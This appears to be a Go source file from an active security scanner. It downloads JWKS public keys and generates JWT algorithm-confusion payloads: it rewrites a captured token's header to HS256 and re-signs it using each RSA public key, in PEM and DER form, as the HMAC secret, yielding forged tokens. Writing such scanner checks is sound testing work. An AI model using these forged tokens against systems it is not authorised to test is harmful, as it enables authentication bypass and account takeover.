package activescan

import (
	"context"
	"crypto/hmac"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"fmt"
	"io"
	"math/big"
	"net/http"
	"time"
)

// fetchJWKSKeys downloads a JWKS document and returns RSA public keys as PEM.
func fetchJWKSKeys(ctx context.Context, url string) ([]string, error) {
	client := &http.Client{Timeout: 10 * time.Second}
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, url, nil)
	if err != nil {
		return nil, err
	}
	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("jwks fetch: status %d", resp.StatusCode)
	}
	data, err := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	if err != nil {
		return nil, err
	}
	return parseJWKS(data)
}

// parseJWKS extracts RSA public keys (PEM) from a JWKS JSON document.
func parseJWKS(data []byte) ([]string, error) {
	var doc struct {
		Keys []struct {
			Kty string `json:"kty"`
			N   string `json:"n"`
			E   string `json:"e"`
		} `json:"keys"`
	}
	if err := json.Unmarshal(data, &doc); err != nil {
		return nil, err
	}
	var out []string
	for _, k := range doc.Keys {
		if k.Kty != "RSA" || k.N == "" || k.E == "" {
			continue
		}
		nBytes, err := base64.RawURLEncoding.DecodeString(k.N)
		if err != nil {
			continue
		}
		eBytes, err := base64.RawURLEncoding.DecodeString(k.E)
		if err != nil {
			continue
		}
		eBig := new(big.Int).SetBytes(eBytes)
		if !eBig.IsInt64() {
			continue
		}
		pub := &rsa.PublicKey{N: new(big.Int).SetBytes(nBytes), E: int(eBig.Int64())}
		der, err := x509.MarshalPKIXPublicKey(pub)
		if err != nil {
			continue
		}
		out = append(out, string(pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: der})))
	}
	return out, nil
}

// pemDERBytes decodes a PEM block to its DER bytes.
func pemDERBytes(pemStr string) []byte {
	block, _ := pem.Decode([]byte(pemStr))
	if block == nil {
		return nil
	}
	return block.Bytes
}

func hmacSHA256B64(data string, key []byte) string {
	mac := hmac.New(sha256.New, key)
	mac.Write([]byte(data))
	return base64.RawURLEncoding.EncodeToString(mac.Sum(nil))
}

// confusionSignatures returns every HMAC signature an attacker could produce
// from the configured public keys (PEM bytes and DER bytes variants — both
// spellings appear in real-world confusion exploits).
func confusionSignatures(hdrB64, payloadB64 string, keysPEM []string) []string {
	var out []string
	data := hdrB64 + "." + payloadB64
	for _, keyPEM := range keysPEM {
		out = append(out, hmacSHA256B64(data, []byte(keyPEM)))
		if der := pemDERBytes(keyPEM); len(der) > 0 {
			out = append(out, hmacSHA256B64(data, der))
		}
	}
	return out
}

// jwtConfusionPayloads re-signs the captured token with each configured
// public key as the HMAC secret (PEM and DER spellings).
func jwtConfusionPayloads(base string, cfg Config) []string {
	prefix, token := splitBearer(base)
	hdrB64, payloadB64, _, ok := jwtParts(token)
	if !ok || len(cfg.JWTPublicKeys) == 0 {
		return nil
	}
	// Preserve kid if present; force alg HS256.
	hdr := map[string]any{}
	if raw, err := b64urlDecode(hdrB64); err == nil {
		_ = json.Unmarshal(raw, &hdr)
	}
	hdr["alg"] = "HS256"
	hdr["typ"] = "JWT"
	hb, _ := json.Marshal(hdr)
	hs256Hdr := b64urlEncode(hb)
	var out []string
	for _, sig := range confusionSignatures(hs256Hdr, payloadB64, cfg.JWTPublicKeys) {
		out = append(out, prefix+hs256Hdr+"."+payloadB64+"."+sig)
	}
	// Deduplicate identical payloads (PEM==DER edge cases aside).
	seen := map[string]bool{}
	uniq := out[:0]
	for _, p := range out {
		if !seen[p] {
			seen[p] = true
			uniq = append(uniq, p)
		}
	}
	return uniq
}
